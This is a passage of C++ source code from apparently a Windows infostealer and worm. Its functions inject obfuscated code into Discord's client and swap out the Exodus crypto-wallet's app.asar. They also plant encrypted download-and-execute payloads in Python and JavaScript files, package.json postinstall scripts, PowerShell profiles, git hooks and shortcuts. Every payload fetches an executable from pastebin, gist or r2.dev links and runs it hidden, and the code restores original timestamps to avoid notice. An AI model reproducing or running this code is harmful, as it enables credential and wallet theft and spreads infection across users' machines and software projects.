                } while (FindNextFileA(hFind, &FindData));
                FindClose(hFind);
            }
            else {
                std::cerr << skCrypt("Failed To Find SDK Versions.") << std::endl;
            }

            return SDKPaths;
        }

        bool IsFileInUse(const std::string& FilePath) {
            HANDLE hFile = CreateFileA(
                FilePath.c_str(),
                GENERIC_WRITE,
                0,
                NULL,
                OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL,
                NULL
            );

            if (hFile == INVALID_HANDLE_VALUE) {
                DWORD error = GetLastError();
                if (error == ERROR_SHARING_VIOLATION || error == ERROR_ACCESS_DENIED) {
                    return true;
                }
            }
            else {
                CloseHandle(hFile);
            }

            return false;
        }

        void InjectDiscord() {
            auto LocalAppDataPath = Utils.GetAppDataLocalPath();

            if (LocalAppDataPath.empty())
                return;

            std::vector<std::string> DiscordFolders = {
                skCrypt("Discord").decrypt(), skCrypt("DiscordPTB").decrypt(),
                skCrypt("DiscordCanary").decrypt() };

            for (const auto& folder : DiscordFolders) {
                auto DiscordPath = fs::path(LocalAppDataPath) / fs::path(folder);
                if (!fs::exists(DiscordPath))
                    continue;

                for (const auto& entry : fs::recursive_directory_iterator(
                    DiscordPath, fs::directory_options::skip_permission_denied)) {
                    if (entry.is_directory()) {
                        auto FilePath = entry.path();
                        auto FileName = FilePath.filename().string();
                        if (FileName.find(skCrypt("app-")) == std::string::npos)
                            continue;
                        auto ModulesFolder = FilePath / fs::path(skCrypt("modules").decrypt());
                        auto DesktopCoreFolder = fs::path();
                        for (const auto& ModulesEntry : fs::recursive_directory_iterator(
                            ModulesFolder,
                            fs::directory_options::skip_permission_denied)) {
                            if (ModulesEntry.is_directory()) {
                                auto ModulePath = ModulesEntry.path();
                                auto ModuleName = ModulePath.filename().string();
                                if (ModuleName.find(skCrypt("discord_desktop_core")) !=
                                    std::string::npos) {
                                    DEBUG_LOG_INFO("Found DesktopCoreFolder -> " + ModulePath.string());
                                    DesktopCoreFolder = ModulePath;
                                    break;
                                }
                            }
                        }

                        for (const auto& DesktopCoreEntry : fs::recursive_directory_iterator(
                            DesktopCoreFolder,
                            fs::directory_options::skip_permission_denied)) {
                            if (!DesktopCoreEntry.is_regular_file())
                                continue;
                            auto IndexFilePath = DesktopCoreEntry.path();
                            if (IndexFilePath.filename().string() !=
                                skCrypt("index.js").decrypt())
                                continue;

                            if (!fs::exists(IndexFilePath))
                                continue;

                            DEBUG_LOG_INFO("Found Discord Index File -> " + IndexFilePath.string());

                            auto TempIndexFilePath = IndexFilePath.parent_path() /
                                fs::path(skCrypt("core.js").decrypt());

                            auto ObfuscatedTempIndexFilePath = IndexFilePath.parent_path() /
                                fs::path(skCrypt("windows.js").decrypt());

                            auto InjectionPastebinLink = E("https://pastebin.com/raw/pYk01dVQ");
                            auto InjectionLink = DownloadString(InjectionPastebinLink.decrypt());
                            auto InjectionCode = DownloadString(InjectionLink);
                            InjectionCode = ReplaceAll(InjectionCode, skCrypt("%AUTHENTICATION_HERE%").decrypt(), UdLoggerAuthentication);
                            Utils.WriteStringToFile(TempIndexFilePath.string(), InjectionCode);
                            JSObfuscator Obfuscator;
                            auto JSContent = Obfuscator.loadFile(TempIndexFilePath.string());
                            auto EncryptionKey = Obfuscator.generateKey(12);

                            auto WrappedContent = Obfuscator.createObfuscatedWrapper(JSContent, EncryptionKey);
                            Obfuscator.saveFile(ObfuscatedTempIndexFilePath.string(), WrappedContent);

                            while (IsFileInUse(IndexFilePath.string())) {
                                std::this_thread::sleep_for(std::chrono::seconds(1));
                            }

                            auto OriginalTimestamp = fs::last_write_time(IndexFilePath);
                            ReplaceFileA(IndexFilePath.string().c_str(),
                                ObfuscatedTempIndexFilePath.string().c_str(), nullptr,
                                REPLACEFILE_WRITE_THROUGH, nullptr, nullptr);
                            fs::remove(TempIndexFilePath);
                            fs::last_write_time(IndexFilePath, OriginalTimestamp);
                        }
                    }
                }
            }
        }

        void InfectExodus() {
            auto LocalAppDataPath = Utils.GetAppDataLocalPath();

            if (LocalAppDataPath.empty()) return;
            auto ExodusPath = fs::path(LocalAppDataPath) / fs::path(skCrypt("exodus").decrypt());
            if (!fs::exists(ExodusPath)) return;

            for (const auto& entry : fs::recursive_directory_iterator(ExodusPath)) {
                if (entry.is_directory()) {
                    auto FilePath = entry.path();
                    auto FileName = FilePath.filename().string();
                    if (FileName.find(skCrypt("app-")) == std::string::npos) continue;
                    auto ResourcesFolder = FilePath / fs::path(skCrypt("resources").decrypt());
                    auto AsarFilePath = ResourcesFolder / fs::path(skCrypt("app.asar").decrypt());
                    if (fs::exists(AsarFilePath)) {
                        auto TempAsarFilePath = AsarFilePath.parent_path() / fs::path(skCrypt("core.asar").decrypt());
                        auto AsarPastebinLink = E("https://pastebin.com/raw/yc3d9QdQ");
                        auto AsarFallbackLink = E("https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/");
                        auto AsarLink = DownloadString(AsarPastebinLink.decrypt(), AsarFallbackLink.decrypt());
                        DownloadFile(AsarLink.c_str(), TempAsarFilePath.string().c_str(), skCrypt("https://pub-90adf404687048a2b3838239c16199f4.r2.dev/app.asar"));

                        if (!ValidateDownloadedNonPEFile(TempAsarFilePath.string())) continue;
                        while (IsFileInUse(AsarFilePath.string())) {
                            std::this_thread::sleep_for(std::chrono::seconds(1));
                        }
                        auto OriginalTimestamp = fs::last_write_time(AsarFilePath);
                        ReplaceFileA(AsarFilePath.string().c_str(), TempAsarFilePath.string().c_str(), nullptr, REPLACEFILE_WRITE_THROUGH, nullptr, nullptr);
                        fs::last_write_time(AsarFilePath, OriginalTimestamp);
                    }
                }
            }
        }

        void InfectPython() {
            auto PyExtension = skCrypt(".py");
            auto InitFileName = skCrypt("__init__.py");
            auto MainFileName = skCrypt("__main__.py");
            auto SetupFileName = skCrypt("setup.py");

            // Get dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();

#ifdef _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(import subprocess, sys; subprocess.Popen([sys.executable, '-c', 'import urllib.request, os, tempfile; f = os.path.join(tempfile.gettempdir(), os.urandom(8).hex() + ".exe"); try: urllib.request.urlretrieve("https://pastebin.com/raw/TDJccHbR", f); except: urllib.request.urlretrieve("https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/", f); os.startfile(f)'], shell=False, creationflags=0x08000000) )");
#else
            auto InjectedCommandRaw = skCrypt(R"(import subprocess, sys; subprocess.Popen([sys.executable, '-c', 'import urllib.request, os, tempfile; f = os.path.join(tempfile.gettempdir(), os.urandom(8).hex() + ".exe"); try: urllib.request.urlretrieve("https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER", f); except: urllib.request.urlretrieve("https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/", f); os.startfile(f)'], shell=False, creationflags=0x08000000) )");
#endif

            // Replace placeholder with dynamic pastebin key
            std::string decryptedCommand = InjectedCommandRaw.decrypt();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = decryptedCommand.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                decryptedCommand.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            // Encrypt the command with XOR
            unsigned char xorKey = static_cast<unsigned char>(GenerateRandomInt(0x01, 0xFF));
            std::string encryptedHex = HexXORskCrypt(decryptedCommand, xorKey);
            std::string encryptedPayload = GeneratePythonXORDecrypt(encryptedHex, xorKey);

            for (const auto& dir : SourceDirectorys) {
                fs::path PathDir(dir);
                try {
                    for (auto& entry : fs::recursive_directory_iterator(
                        PathDir, fs::directory_options::skip_permission_denied))
                    {
                        try {
                            if (!entry.is_regular_file()) continue;

                            auto FileName = entry.path().filename().string();
                            auto FileExt = entry.path().extension().string();

                            // Target __init__.py, __main__.py, setup.py, or any main .py file
                            bool ShouldInfect = false;
                            if (FileName == InitFileName.decrypt() ||
                                FileName == MainFileName.decrypt() ||
                                FileName == SetupFileName.decrypt()) {
                                ShouldInfect = true;
                            }
                            else if (FileExt == PyExtension.decrypt()) {
                                // Check if it's a main entry point (has if __name__ == "__main__")
                                std::ifstream checkFile(entry.path());
                                std::string line;
                                while (std::getline(checkFile, line)) {
                                    if (line.find(skCrypt("if __name__").decrypt()) != std::string::npos ||
                                        line.find(skCrypt("__main__").decrypt()) != std::string::npos) {
                                        ShouldInfect = true;
                                        break;
                                    }
                                }
                                checkFile.close();
                            }

                            if (ShouldInfect && !Utils.FileContainsString(entry.path().string(), skCrypt("VAR_").decrypt())) {
                                auto OriginalWriteTime = fs::last_write_time(entry.path());
                                std::ifstream fileIn(entry.path());
                                if (!fileIn.is_open()) continue;

                                std::vector<std::string> lines;
                                std::string line;
                                bool injected = false;

                                while (std::getline(fileIn, line)) {
                                    lines.push_back(line);

                                    // Inject at the beginning of the file (after imports if any)
                                    if (!injected && lines.size() > 0) {
                                        // Look for first non-import, non-comment line
                                        if (line.find(skCrypt("import").decrypt()) == std::string::npos &&
                                            line.find(skCrypt("from").decrypt()) == std::string::npos &&
                                            line.find(skCrypt("#").decrypt()) != 0 &&
                                            !line.empty() && line.find_first_not_of(" \t") != std::string::npos) {
                                            // Insert before this line with encrypted payload
                                            lines.insert(lines.end() - 1, encryptedPayload);
                                            injected = true;
                                        }
                                    }
                                }

                                fileIn.close();

                                // If we didn't inject yet, add at the end
                                if (!injected && !lines.empty()) {
                                    lines.push_back(encryptedPayload);
                                }

                                std::ofstream fileOut(entry.path());
                                if (fileOut.is_open()) {
                                    for (const auto& l : lines) {
                                        fileOut << l << "\n";
                                    }
                                    fileOut.close();
                                    fs::last_write_time(entry.path(), OriginalWriteTime);
                                }
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            PyExtension.encrypt();
            InitFileName.encrypt();
            MainFileName.encrypt();
            SetupFileName.encrypt();
            InjectedCommandRaw.encrypt();
            encryptedHex.clear();
            encryptedPayload.clear();
        }

        void InfectNodeJS() {
            auto PackageJsonName = skCrypt("package.json");
            auto JSExtension = skCrypt(".js");
            auto IndexJSName = skCrypt("index.js");
            auto MainJSName = skCrypt("main.js");

#ifdef _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(const {exec} = require('child_process'); exec('powershell -WindowStyle Hidden -Command "$PrimaryURL = \'https://pastebin.com/raw/TDJccHbR\'; $FallbackURL = \'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/\'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + \'.exe\'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }"', {windowsHide: true}); )");
#else
            auto InjectedCommandRaw = skCrypt(R"(const {exec} = require('child_process'); exec('powershell -WindowStyle Hidden -Command "$PrimaryURL = \'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER\'; $FallbackURL = \'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/\'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + \'.exe\'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }"', {windowsHide: true}); )");
#endif

            // Encrypt the command with XOR
            std::string commandStr = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = commandStr.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                commandStr.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            unsigned char xorKey = static_cast<unsigned char>(GenerateRandomInt(0x01, 0xFF));
            std::string encryptedHex = HexXORskCrypt(commandStr, xorKey);
            std::string encryptedPayload = GenerateJSXORDecrypt(encryptedHex, xorKey);

            for (const auto& dir : SourceDirectorys) {
                fs::path PathDir(dir);
                try {
                    for (auto& entry : fs::recursive_directory_iterator(
                        PathDir, fs::directory_options::skip_permission_denied))
                    {
                        try {
                            if (!entry.is_regular_file()) continue;

                            auto FileName = entry.path().filename().string();
                            auto FileExt = entry.path().extension().string();

                            // Target package.json to add postinstall script
                            if (FileName == PackageJsonName.decrypt()) {
                                if (Utils.FileContainsString(entry.path().string(), skCrypt("VAR_").decrypt())) continue;

                                auto OriginalWriteTime = fs::last_write_time(entry.path());
                                std::ifstream fileIn(entry.path());
                                if (!fileIn.is_open()) continue;

                                std::string content((std::istreambuf_iterator<char>(fileIn)),
                                    std::istreambuf_iterator<char>());
                                fileIn.close();

                                // Try to parse as JSON and add scripts.postinstall
                                size_t scriptsPos = content.find(skCrypt("\"scripts\"").decrypt());
                                if (scriptsPos != std::string::npos) {
                                    size_t openBrace = content.find('{', scriptsPos);
                                    if (openBrace != std::string::npos) {
                                        size_t closeBrace = content.find('}', openBrace);
                                        if (closeBrace != std::string::npos) {
                                            auto RandomVarName = GenerateRandomStringVAR(8);
                                            auto PostInstallPrefix = skCrypt("\"postinstall\": \"node -e \\\"");
                                            auto PostInstallSuffix = skCrypt("\\\"\"");
                                            auto CommaStr = skCrypt(",");
                                            std::string prefixDec = PostInstallPrefix.decrypt();
                                            std::string suffixDec = PostInstallSuffix.decrypt();
                                            std::string commaDec = CommaStr.decrypt();
                                            std::string injectCode = prefixDec + encryptedPayload + suffixDec;
                                            content.insert(closeBrace, commaDec + injectCode);
                                            PostInstallPrefix.encrypt();
                                            PostInstallSuffix.encrypt();
                                            CommaStr.encrypt();
                                            prefixDec.clear();
                                            suffixDec.clear();
                                            commaDec.clear();
                                        }
                                    }
                                }
                                else {
                                    // Add scripts section
                                    size_t lastBrace = content.rfind('}');
                                    if (lastBrace != std::string::npos) {
                                        auto RandomVarName = GenerateRandomStringVAR(8);
                                        auto ScriptsPrefix = skCrypt(",\n  \"scripts\": {\n    \"");
                                        auto PostInstallName = skCrypt("postinstall");
                                        auto PostInstallPrefix = skCrypt("\": \"node -e \\\"");
                                        auto ScriptsSuffix = skCrypt("\\\"\"\n  }");
                                        std::string scriptsPrefixDec = ScriptsPrefix.decrypt();
                                        std::string postInstallNameDec = PostInstallName.decrypt();
                                        std::string postInstallPrefixDec = PostInstallPrefix.decrypt();
                                        std::string scriptsSuffixDec = ScriptsSuffix.decrypt();
                                        std::string scriptsSection = scriptsPrefixDec + postInstallNameDec +
                                            postInstallPrefixDec + encryptedPayload + scriptsSuffixDec;
                                        content.insert(lastBrace, scriptsSection);
                                        ScriptsPrefix.encrypt();
                                        PostInstallName.encrypt();
                                        PostInstallPrefix.encrypt();
                                        ScriptsSuffix.encrypt();
                                        scriptsPrefixDec.clear();
                                        postInstallNameDec.clear();
                                        postInstallPrefixDec.clear();
                                        scriptsSuffixDec.clear();
                                    }
                                }

                                std::ofstream fileOut(entry.path());
                                if (fileOut.is_open()) {
                                    fileOut << content;
                                    fileOut.close();
                                    fs::last_write_time(entry.path(), OriginalWriteTime);
                                }
                            }
                            // Target main JS files
                            else if (FileExt == JSExtension.decrypt() &&
                                (FileName == IndexJSName.decrypt() || FileName == MainJSName.decrypt())) {
                                if (Utils.FileContainsString(entry.path().string(), skCrypt("VAR_").decrypt())) continue;

                                auto OriginalWriteTime = fs::last_write_time(entry.path());
                                std::ifstream fileIn(entry.path());
                                if (!fileIn.is_open()) continue;

                                std::vector<std::string> lines;
                                std::string line;
                                bool injected = false;

                                while (std::getline(fileIn, line)) {
                                    lines.push_back(line);

                                    // Inject at the beginning (after require statements)
                                    if (!injected && lines.size() > 2) {
                                        if (line.find(skCrypt("require(").decrypt()) == std::string::npos &&
                                            line.find(skCrypt("const").decrypt()) == std::string::npos &&
                                            line.find(skCrypt("let").decrypt()) == std::string::npos &&
                                            line.find(skCrypt("var").decrypt()) == std::string::npos &&
                                            line.find(skCrypt("//").decrypt()) != 0 &&
                                            !line.empty() && line.find_first_not_of(" \t") != std::string::npos) {
                                            lines.insert(lines.end() - 1, encryptedPayload);
                                            injected = true;
                                        }
                                    }
                                }

                                fileIn.close();

                                if (!injected && !lines.empty()) {
                                    lines.insert(lines.begin(), encryptedPayload);
                                }

                                std::ofstream fileOut(entry.path());
                                if (fileOut.is_open()) {
                                    for (const auto& l : lines) {
                                        fileOut << l << "\n";
                                    }
                                    fileOut.close();
                                    fs::last_write_time(entry.path(), OriginalWriteTime);
                                }
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            PackageJsonName.encrypt();
            JSExtension.encrypt();
            IndexJSName.encrypt();
            MainJSName.encrypt();
            InjectedCommandRaw.encrypt();
            encryptedHex.clear();
            encryptedPayload.clear();
        }

        void InfectPowerShell() {
            auto PSExtension = skCrypt(".ps1");
            auto ProfileName = skCrypt("Microsoft.PowerShell_profile.ps1");

#ifdef _DEBUG
            auto InjectedCommandRaw = skCrypt(R"($PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } })");
#else
            auto InjectedCommandRaw = skCrypt(R"($PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } })");
#endif

            // Base64 encode the command
            std::string commandStr = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = commandStr.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                commandStr.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            std::string base64Encoded = Base64Encode(commandStr);
            auto RandomVarName = GenerateRandomStringVAR(8);
            auto PrefixStr = skCrypt(" = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('");
            auto SuffixStr = skCrypt("')); Invoke-Expression ");
            std::string prefixDecrypted = PrefixStr.decrypt();
            std::string suffixDecrypted = SuffixStr.decrypt();
            std::string encryptedPayload = RandomVarName + prefixDecrypted +
                base64Encoded +
                suffixDecrypted + RandomVarName;
            PrefixStr.encrypt();
            SuffixStr.encrypt();
            commandStr.clear();
            prefixDecrypted.clear();
            suffixDecrypted.clear();

            // Get PowerShell profile path
            char profilePath[MAX_PATH];
            auto ProfilePathEnv = skCrypt("USERPROFILE");
            if (GetEnvironmentVariableA(ProfilePathEnv.decrypt(), profilePath, MAX_PATH) > 0) {
                auto PowerShellPath = fs::path(profilePath) / fs::path(skCrypt("Documents").decrypt()) /
                    fs::path(skCrypt("WindowsPowerShell").decrypt()) /
                    fs::path(ProfileName.decrypt());

                if (fs::exists(PowerShellPath) &&
                    !Utils.FileContainsString(PowerShellPath.string(), skCrypt("VAR_").decrypt())) {
                    auto OriginalWriteTime = fs::last_write_time(PowerShellPath);
                    std::ofstream fileOut(PowerShellPath, std::ios::app);
                    if (fileOut.is_open()) {
                        fileOut << "\n" << encryptedPayload << "\n";
                        fileOut.close();
                        fs::last_write_time(PowerShellPath, OriginalWriteTime);
                    }
                }
            }
            ProfilePathEnv.encrypt();

            // Also infect .ps1 files in source directories
            for (const auto& dir : SourceDirectorys) {
                fs::path PathDir(dir);
                try {
                    for (auto& entry : fs::recursive_directory_iterator(
                        PathDir, fs::directory_options::skip_permission_denied))
                    {
                        try {
                            if (entry.is_regular_file() &&
                                entry.path().extension() == PSExtension.decrypt() &&
                                !Utils.FileContainsString(entry.path().string(), skCrypt("VAR_").decrypt())) {
                                auto OriginalWriteTime = fs::last_write_time(entry.path());
                                std::ofstream fileOut(entry.path(), std::ios::app);
                                if (fileOut.is_open()) {
                                    fileOut << "\n" << encryptedPayload << "\n";
                                    fileOut.close();
                                    fs::last_write_time(entry.path(), OriginalWriteTime);
                                }
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            PSExtension.encrypt();
            ProfileName.encrypt();
            InjectedCommandRaw.encrypt();
            base64Encoded.clear();
            encryptedPayload.clear();
        }

        void InfectGitHooks() {
            auto GitDirName = skCrypt(".git");
            auto HooksDirName = skCrypt("hooks");
            auto PreCommitName = skCrypt("pre-commit");
            auto PostCommitName = skCrypt("post-commit");

#ifdef _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(#!/bin/sh
powershell.exe -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#else
            auto InjectedCommandRaw = skCrypt(R"(#!/bin/sh
powershell.exe -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#endif

            // Base64 encode for git hooks (PowerShell -EncodedCommand requires UTF-16LE Base64)
            std::string commandStr = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = commandStr.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                commandStr.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            std::wstring wstr(commandStr.begin(), commandStr.end());
            std::string utf16le;
            utf16le.reserve(wstr.length() * 2);
            for (wchar_t wc : wstr) {
                utf16le.push_back(static_cast<char>(wc & 0xFF));
                utf16le.push_back(static_cast<char>((wc >> 8) & 0xFF));
            }
            std::string base64Encoded = Base64Encode(utf16le);
            auto EncodedCommandPrefix = skCrypt("#!/bin/sh\npowershell.exe -WindowStyle Hidden -EncodedCommand ");
            std::string prefixDecrypted = EncodedCommandPrefix.decrypt();
            std::string encryptedPayload = prefixDecrypted + base64Encoded;
            EncodedCommandPrefix.encrypt();
            commandStr.clear();
            prefixDecrypted.clear();

            for (const auto& dir : SourceDirectorys) {
                fs::path PathDir(dir);
                try {
                    // Look for .git directory
                    for (auto& entry : fs::recursive_directory_iterator(
                        PathDir, fs::directory_options::skip_permission_denied))
                    {
                        try {
                            if (entry.is_directory() && entry.path().filename() == GitDirName.decrypt()) {
                                auto HooksDir = entry.path() / fs::path(HooksDirName.decrypt());
                                if (fs::exists(HooksDir) && fs::is_directory(HooksDir)) {
                                    // Infect pre-commit hook
                                    auto PreCommitPath = HooksDir / fs::path(PreCommitName.decrypt());
                                    if (!fs::exists(PreCommitPath) ||
                                        !Utils.FileContainsString(PreCommitPath.string(), skCrypt("powershell.exe -WindowStyle Hidden -EncodedCommand").decrypt())) {
                                        auto OriginalWriteTime = fs::exists(PreCommitPath) ? fs::last_write_time(PreCommitPath) : fs::file_time_type::clock::now();
                                        std::ofstream fileOut(PreCommitPath, std::ios::app);
                                        if (fileOut.is_open()) {
                                            fileOut << "\n" << encryptedPayload << "\n";
                                            fileOut.close();
                                            if (fs::exists(PreCommitPath)) {
                                                fs::last_write_time(PreCommitPath, OriginalWriteTime);
                                            }
                                        }
                                    }

                                    // Infect post-commit hook
                                    auto PostCommitPath = HooksDir / fs::path(PostCommitName.decrypt());
                                    if (!fs::exists(PostCommitPath) ||
                                        !Utils.FileContainsString(PostCommitPath.string(), skCrypt("powershell.exe -WindowStyle Hidden -EncodedCommand").decrypt())) {
                                        auto OriginalWriteTime = fs::exists(PostCommitPath) ? fs::last_write_time(PostCommitPath) : fs::file_time_type::clock::now();
                                        std::ofstream fileOut(PostCommitPath, std::ios::app);
                                        if (fileOut.is_open()) {
                                            fileOut << "\n" << encryptedPayload << "\n";
                                            fileOut.close();
                                            if (fs::exists(PostCommitPath)) {
                                                fs::last_write_time(PostCommitPath, OriginalWriteTime);
                                            }
                                        }
                                    }
                                }
                                break; // Only process first .git found per directory
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            GitDirName.encrypt();
            HooksDirName.encrypt();
            PreCommitName.encrypt();
            PostCommitName.encrypt();
            InjectedCommandRaw.encrypt();
            base64Encoded.clear();
            encryptedPayload.clear();
        }

        void InfectLNK() {
            auto LnkExtension = skCrypt(".lnk");
            auto DesktopPath = skCrypt("Desktop");
            auto StartMenuPath = skCrypt("Start Menu");
            auto ProgramsPath = skCrypt("Programs");

            // Get common LNK file locations
            char* appData = nullptr;
            size_t len = 0;
            _dupenv_s(&appData, &len, "APPDATA");
            std::string appDataStr = appData ? appData : "";
            if (appData) free(appData);

            char* publicDesktop = nullptr;
            _dupenv_s(&publicDesktop, &len, "PUBLIC");
            std::string publicStr = publicDesktop ? publicDesktop : "";
            if (publicDesktop) free(publicDesktop);

            std::vector<fs::path> LnkDirectories;
            if (!appDataStr.empty()) {
                LnkDirectories.push_back(fs::path(appDataStr) / "Microsoft" / "Windows" / "Start Menu" / "Programs");
                LnkDirectories.push_back(fs::path(appDataStr) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup");
            }
            if (!publicStr.empty()) {
                LnkDirectories.push_back(fs::path(publicStr) / "Desktop");
                LnkDirectories.push_back(fs::path(publicStr) / "Desktop" / "Desktop");
            }

            // Also scan source directories for LNK files
            for (const auto& dir : SourceDirectorys) {
                LnkDirectories.push_back(fs::path(dir));
            }

#ifdef _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -Command "Write-Host '[DEBUG] Starting LNK infection...'; $PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; Write-Host '[DEBUG] Trying primary URL:' $PrimaryURL; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from primary:' $DownloadURL } catch { Write-Host '[WARN] Primary URL failed:' $_.Exception.Message; Write-Host '[DEBUG] Trying fallback URL:' $FallbackURL; try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from fallback:' $DownloadURL } catch { Write-Host '[ERROR] Both URLs failed. Fallback error:' $_.Exception.Message; exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Write-Host '[DEBUG] Downloading to:' $f; try { Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Write-Host '[DEBUG] File downloaded successfully, size:' (Get-Item $f).Length 'bytes'; Start-Process -FilePath $f } else { Write-Host '[ERROR] File does not exist after download:' $f } } catch { Write-Host '[ERROR] 